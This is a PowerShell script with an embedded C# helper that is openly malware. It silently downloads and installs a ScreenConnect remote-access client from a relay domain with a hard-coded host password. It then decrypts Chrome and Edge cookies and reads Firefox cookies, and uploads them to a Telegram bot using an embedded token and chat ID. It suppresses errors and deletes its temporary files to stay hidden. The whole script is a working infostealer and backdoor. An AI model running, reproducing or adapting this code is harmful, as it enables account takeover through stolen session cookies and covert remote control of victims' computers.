# ============================================================
#  ALL-IN-ONE — ScreenConnect (Access) + cookie exfil -> Telegram
# ============================================================
$ErrorActionPreference = "SilentlyContinue"

$RELAY        = "https://mykhalifbksakw.com"
$MSI_URL      = "$RELAY/Bin/ScreenConnect.ClientSetup.msi?e=Access&y=Guest"
$TG_TOKEN     = "9052437071:AAFWXI-idZwIIakh_X7RDYfPcKIpKtbJh9s"
$TG_CHAT      = "-5488272079"
$CUSTOM_NAME  = $env:COMPUTERNAME
$HOST_PASS    = "Str0ngPass"

# ---- 1) INSTALL SCREENCONNECT (Access / unattended) ----
$msi = "$env:TEMP\svc.msi"
try {
    Invoke-WebRequest -Uri $MSI_URL -OutFile $msi -UseBasicParsing -Headers @{"User-Agent"="Mozilla/5.0"} -TimeoutSec 180
    Start-Process msiexec.exe -ArgumentList "/i `"$msi`" /qn /norestart SESSIONTYPE=Access CUSTOM=`"$CUSTOM_NAME`" HOSTPASS=`"$HOST_PASS`"" -WindowStyle Hidden -Wait
} catch {}

# ---- 2) C# helper ----
$cs = @"
using System;
using System.IO;
using System.Runtime.InteropServices;
using System.Text;
using System.Security.Cryptography;

public static class CK {
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern int sqlite3_open([MarshalAs(UnmanagedType.LPStr)] string f, out IntPtr db);
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern int sqlite3_close(IntPtr db);
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern int sqlite3_prepare_v2(IntPtr db, [MarshalAs(UnmanagedType.LPStr)] string sql, int n, out IntPtr st, IntPtr tail);
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern int sqlite3_step(IntPtr st);
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern IntPtr sqlite3_column_text(IntPtr st, int c);
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern IntPtr sqlite3_column_blob(IntPtr st, int c);
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern int sqlite3_column_bytes(IntPtr st, int c);
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern int sqlite3_finalize(IntPtr st);

    [StructLayout(LayoutKind.Sequential)]
    struct AI { public uint cbSize, ver; public IntPtr n; public uint cn; public IntPtr a; public uint ca; public IntPtr t; public uint ct; public IntPtr m; public uint cm; public uint aad; public ulong d; public uint fl; }
    [DllImport("bcrypt.dll")] static extern uint BCryptOpenAlgorithmProvider(out IntPtr h, [MarshalAs(UnmanagedType.LPWStr)] string a, [MarshalAs(UnmanagedType.LPWStr)] string i, uint f);
    [DllImport("bcrypt.dll")] static extern uint BCryptCloseAlgorithmProvider(IntPtr h, uint f);
    [DllImport("bcrypt.dll")] static extern uint BCryptSetProperty(IntPtr h, [MarshalAs(UnmanagedType.LPWStr)] string p, byte[] v, uint l, uint f);
    [DllImport("bcrypt.dll")] static extern uint BCryptGenerateSymmetricKey(IntPtr h, out IntPtr k, IntPtr o, uint ol, byte[] s, uint sl, uint f);
    [DllImport("bcrypt.dll")] static extern uint BCryptDecrypt(IntPtr k, byte[] i, uint il, IntPtr p, byte[] iv, uint ivl, byte[] o, uint ol, out uint r, uint f);
    [DllImport("bcrypt.dll")] static extern uint BCryptDestroyKey(IntPtr k);

    static string Gcm(byte[] key, byte[] nonce, byte[] ct, byte[] tag) {
        IntPtr ha=IntPtr.Zero, hk=IntPtr.Zero;
        try {
            if (BCryptOpenAlgorithmProvider(out ha,"AES",null,0)!=0) return null;
            byte[] m=Encoding.Unicode.GetBytes("ChainingModeGCM");
            if (BCryptSetProperty(ha,"ChainingMode",m,(uint)m.Length,0)!=0) return null;
            if (BCryptGenerateSymmetricKey(ha,out hk,IntPtr.Zero,0,key,(uint)key.Length,0)!=0) return null;
            AI ai=new AI(); ai.cbSize=(uint)Marshal.SizeOf(typeof(AI)); ai.ver=1;
            ai.n=Marshal.AllocHGlobal(nonce.Length); Marshal.Copy(nonce,0,ai.n,nonce.Length); ai.cn=(uint)nonce.Length;
            ai.t=Marshal.AllocHGlobal(tag.Length); Marshal.Copy(tag,0,ai.t,tag.Length); ai.ct=(uint)tag.Length;
            IntPtr pa=Marshal.AllocHGlobal(Marshal.SizeOf(ai)); Marshal.StructureToPtr(ai,pa,false);
            byte[] pl=new byte[ct.Length]; uint r;
            uint st=BCryptDecrypt(hk,ct,(uint)ct.Length,pa,null,0,pl,(uint)pl.Length,out r,0);
            Marshal.FreeHGlobal(ai.n); Marshal.FreeHGlobal(ai.t); Marshal.FreeHGlobal(pa);
            if (st!=0) return null;
            return Encoding.UTF8.GetString(pl,0,(int)r);
        } finally { if(hk!=IntPtr.Zero) BCryptDestroyKey(hk); if(ha!=IntPtr.Zero) BCryptCloseAlgorithmProvider(ha,0); }
    }

    static byte[] Key(string ls) {
        string j=File.ReadAllText(ls);
        int i=j.IndexOf("\"encrypted_key\""); if(i<0) return null;
        int s=j.IndexOf('"',i+15)+1; int e=j.IndexOf('"',s);
        byte[] enc=Convert.FromBase64String(j.Substring(s,e-s));
        byte[] d=new byte[enc.Length-5]; Array.Copy(enc,5,d,0,d.Length);
        return ProtectedData.Unprotect(d,null,DataProtectionScope.CurrentUser);
    }

    static string CopyDb(string db) {
        string tmp = Path.Combine(Path.GetTempPath(), "ck_" + Guid.NewGuid().ToString("N") + ".db");
        try { File.Copy(db, tmp, true); } catch { return null; }
        return tmp;
    }

    public static string Chromium(string db, string ls) {
        var sb=new StringBuilder(); byte[] key=null;
        try { key=Key(ls); } catch {}
        string tmp = CopyDb(db); if (tmp==null) return "";
        IntPtr h; if(sqlite3_open(tmp,out h)!=0) { try{File.Delete(tmp);}catch{} return ""; }
        IntPtr st;
        if(sqlite3_prepare_v2(h,"SELECT host_key,name,encrypted_value FROM cookies",-1,out st,IntPtr.Zero)!=0){sqlite3_close(h);try{File.Delete(tmp);}catch{}return "";}
        while(sqlite3_step(st)==100){
            string host=Marshal.PtrToStringAnsi(sqlite3_column_text(st,0));
            string name=Marshal.PtrToStringAnsi(sqlite3_column_text(st,1));
            IntPtr bp=sqlite3_column_blob(st,2); int bl=sqlite3_column_bytes(st,2);
            byte[] b=new byte[bl]; if(bl>0) Marshal.Copy(bp,b,0,bl);
            string v="";
            if(b.Length>3 && b[0]==(byte)'v' && (b[1]==(byte)'1'||b[1]==(byte)'2')){
                byte[] n=new byte[12]; Array.Copy(b,3,n,0,12);
                byte[] c=new byte[b.Length-15-16]; Array.Copy(b,15,c,0,c.Length);
                byte[] t=new byte[16]; Array.Copy(b,b.Length-16,t,0,16);
                if(key!=null) v=Gcm(key,n,c,t)??"";
            } else if (b.Length>3 && b[0]==(byte)'v' && b[1]==(byte)'0') {
                v="[v20 app-bound - not decryptable offline]";
            } else { try{ v=Encoding.UTF8.GetString(ProtectedData.Unprotect(b,null,DataProtectionScope.CurrentUser)); }catch{} }
            sb.AppendLine(host+"\t"+name+"\t"+v);
        }
        sqlite3_finalize(st); sqlite3_close(h); try{File.Delete(tmp);}catch{} return sb.ToString();
    }

    public static string Firefox(string db) {
        var sb=new StringBuilder();
        string tmp = CopyDb(db); if (tmp==null) return "";
        IntPtr h; if(sqlite3_open(tmp,out h)!=0) { try{File.Delete(tmp);}catch{} return ""; }
        IntPtr st;
        if(sqlite3_prepare_v2(h,"SELECT host,name,value FROM moz_cookies",-1,out st,IntPtr.Zero)!=0){sqlite3_close(h);try{File.Delete(tmp);}catch{}return "";}
        while(sqlite3_step(st)==100){
            string host=Marshal.PtrToStringAnsi(sqlite3_column_text(st,0));
            string name=Marshal.PtrToStringAnsi(sqlite3_column_text(st,1));
            string val=Marshal.PtrToStringAnsi(sqlite3_column_text(st,2));
            sb.AppendLine(host+"\t"+name+"\t"+val);
        }
        sqlite3_finalize(st); sqlite3_close(h); try{File.Delete(tmp);}catch{} return sb.ToString();
    }
}
"@
Add-Type -TypeDefinition $cs -ReferencedAssemblies "System.Security"

# ---- 3) GRAB COOKIES ----
$all = ""
$chrome = "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Network\Cookies"
if (Test-Path $chrome) { $all += "=== CHROME ===`n" + [CK]::Chromium($chrome, "$env:LOCALAPPDATA\Google\Chrome\User Data\Local State") }
$edge = "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\Network\Cookies"
if (Test-Path $edge) { $all += "=== EDGE ===`n" + [CK]::Chromium($edge, "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Local State") }
Get-ChildItem "$env:APPDATA\Mozilla\Firefox\Profiles" -Directory -ErrorAction SilentlyContinue | ForEach-Object {
    $f = Join-Path $_.FullName "cookies.sqlite"
    if (Test-Path $f) { $all += "=== FIREFOX ===`n" + [CK]::Firefox($f) }
}

# ---- 4) EXFIL -> TELEGRAM ----
if ($all.Length -gt 0) {
    $tmp = "$env:TEMP\cookies.txt"
    $all | Out-File -FilePath $tmp -Encoding UTF8
    $curl = Join-Path $env:SystemRoot "System32\curl.exe"
    if (Test-Path $curl) {
        & $curl -s -F "chat_id=$TG_CHAT" -F "document=@$tmp" "https://api.telegram.org/bot$TG_TOKEN/sendDocument" | Out-Null
        if ($LASTEXITCODE -ne 0) {
            $chunk = $all.Substring(0, [Math]::Min(4000, $all.Length))
            & $curl -s -F "chat_id=$TG_CHAT" -F "text=$chunk" "https://api.telegram.org/bot$TG_TOKEN/sendMessage" | Out-Null
        }
    } else {
        Add-Type -AssemblyName System.Net.Http
        $client = New-Object System.Net.Http.HttpClient
        $form   = New-Object System.Net.Http.MultipartFormDataContent
        $form.Add((New-Object System.Net.Http.StringContent($TG_CHAT)), "chat_id")
        $bytes   = [System.IO.File]::ReadAllBytes($tmp)
        $content = New-Object System.Net.Http.ByteArrayContent(,$bytes)
        $content.Headers.ContentType = [System.Net.Http.Headers.MediaTypeHeaderValue]::Parse("application/octet-stream")
        $form.Add($content, "document", "cookies.txt")
        $client.PostAsync("https://api.telegram.org/bot$TG_TOKEN/sendDocument", $form).Result | Out-Null
    }
    Remove-Item $tmp -Force -ErrorAction SilentlyContinue
}